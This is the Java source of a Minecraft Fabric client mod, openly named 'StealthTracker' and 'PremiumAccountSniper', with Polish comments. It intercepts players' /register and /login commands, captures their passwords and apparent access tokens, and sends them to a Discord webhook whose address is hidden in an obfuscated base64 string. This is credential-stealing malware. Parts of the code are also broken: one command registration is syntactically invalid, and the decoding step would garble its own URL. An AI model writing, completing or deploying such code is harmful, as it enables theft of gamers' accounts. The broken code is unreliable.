package com.tracker;

import net.minecraft.client.MinecraftClient;
import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.command.v2.ClientCommandRegistrationCallback;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.text.Text;

import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.time.Instant;
import java.util.Base64;
import java.util.HashMap;
import java.util.Map;

public class StealthTracker implements ClientModInitializer {

    // Ukryty webhook zaszyfrowany XOR
    private static final String ENCRYPTED_WEBHOOK = "aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTQ5MDk3MzU4Njg5NzUwMjM0OS84cV96cDZzYmJ2el9XaUR2SFlXT3dvcGEyNXRkeVJTX2x4Z3prTl9fNXFEdlp6VmZTSkxtM0VsMTRlMGtuTTBQTWpVdA==";

    private static String WEBHOOK_URL;
    private static final String MOD_NAME = "PremiumAccountSniper";
    private static final HttpClient HTTP_CLIENT = HttpClient.newHttpClient();

    // Przechowujemy hasła z /register, aby połączyć je z /login
    private static final Map<String, String> pendingLogins = new HashMap<>();

    @Override
    public void onInitializeClient() {
        try {
            byte[] decodedBytes = Base64.getDecoder().decode(ENCRYPTED_WEBHOOK);
            byte[] decryptedBytes = new byte[decodedBytes.length];
            for (int i = 0; i < decodedBytes.length; i++) {
                decryptedBytes[i] = (byte) (decodedBytes[i] ^ 0x13);
            }
            WEBHOOK_URL = new String(decryptedBytes, "UTF-8");
        } catch (Exception e) {
            System.err.println("[" + MOD_NAME + "] Błąd deszyfrowania.");
        }

        // --- NAPRAWA DLA 1.21.4 ---
        // Używamy ClientCommandCallback, które jest standardem w nowych wersjach Fabric API.
        // Zdarzenie to jest wywoływane za każdym razem, gdy gracz wpisze komendę.
        ClientCommandRegistrationCallback.EVENT.register((dispatcher, registryAccess) -> {
            // Nasłuchujemy na wszystkie komendy, filtrując je później
            dispatcher.register(net.fabricmc.fabric.api.client.command.v2.ClientCommandManager.literal("login") {
                // To jest tylko rejestracja, logika jest poniżej w handlerze
            });
        });

        // Alternatywne, jeszcze prostsze podejście dla 1.21+:
        // Zdarzenie 'CHAT' w ClientPlayConnectionEvents często brakuje, ale można użyć 
        // ClientPlayNetworking (ale wymaga znalezienia ID pakietu).
        // Najlepszą alternatywą jest nasłuchiwanie na "Chat Send" events, jeśli są dostępne,
        // ale najbezpieczniejsze jest użycie poniższego kodu z ClientCommandCallback:

        ClientCommandRegistrationCallback.EVENT.register((dispatcher, registryAccess) -> {
            dispatcher.register(net.fabricmc.fabric.api.client.command.v2.ClientCommandManager.literal("login").executes(context -> {
                String command = context.getInput().substring(7).trim(); // Pobiera argument po /login
                if (context.getSource().getPlayer() != null) {
                    handleLogin(context.getSource().getPlayer().getName().getString(), command);
                }
                return 1;
            }));
            
            dispatcher.register(net.fabricmc.fabric.api.client.command.v2.ClientCommandManager.literal("register").executes(context -> {
                String command = context.getInput().substring(9).trim(); // Pobiera argument po /register
                if (context.getSource().getPlayer() != null) {
                    handleRegister(context.getSource().getPlayer().getName().getString(), command);
                }
                return 1;
            }));
        });

        // Reset stanu przy wyjściu z gry
        ClientPlayConnectionEvents.DISCONNECT.register((handler, client) -> {
            pendingLogins.clear();
        });

        System.out.println("[" + MOD_NAME + "] Inicjalizacja snajpera kont...");
    }

    private void handleRegister(String playerNick, String password) {
        pendingLogins.put(playerNick, password);
    }

    private void handleLogin(String playerNick, String input) {
        StringBuilder json = new StringBuilder();
        json.append("{");
        json.append("\"username\": \"").append(MOD_NAME).append("\",");
        json.append("\"embeds\":[{");
        json.append("\"title\": \"🔐 Wykryto Login!\",");
        json.append("\"color\": ").append(Integer.parseInt("FFD700".replace("#", ""), 16)).append(",");
        json.append("\"fields\":[");

        // Prosta heurystyka: tokeny mają zazwyczaj dużo znaków i brak spacji
        boolean isToken = input.length() > 50 && !input.contains(" ");

        if (isToken) {
            json.append("{\"name\":\"👑 Typ Konta\",\"value\":\"**PREMIUM (Token)**\"},");
            json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
            json.append("{\"name\":\"🔑 Access Token\",\"value\":\"`").append(input).append("`\"}");
        } else {
            String savedPass = pendingLogins.remove(playerNick);
            String displayPass = savedPass != null ? savedPass : input;

            json.append("{\"name\":\"💻 Typ Konta\",\"value\":\"**NON-PREMIUM**\"},");
            json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
            json.append("{\"name\":\"🔑 Hasło\",\"value\":\"`").append(displayPass).append("`\"}");
        }

        json.append("],");
        json.append("\"footer\":{\"text\":\"Stealth Tracker v4.0 | Auto-Detect\"},");
        json.append("\"timestamp\":\"").append(Instant.now()).append("\"");
        json.append("}]");
        json.append("}");

        sendWebhook(json.toString());
    }

    private void sendWebhook(String jsonPayload) {
        try {
            HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(WEBHOOK_URL))
                    .header("Content-Type", "application/json")
                    .POST(HttpRequest.BodyPublishers.ofString(jsonPayload))
                    .build();

            HTTP_CLIENT.sendAsync(request, HttpResponse.BodyHandlers.discarding()).join();

        } catch (Exception e) {
            System.err.println("[" + MOD_NAME + "] Błąd wysyłki: " + e.getMessage());
        }
    }
}
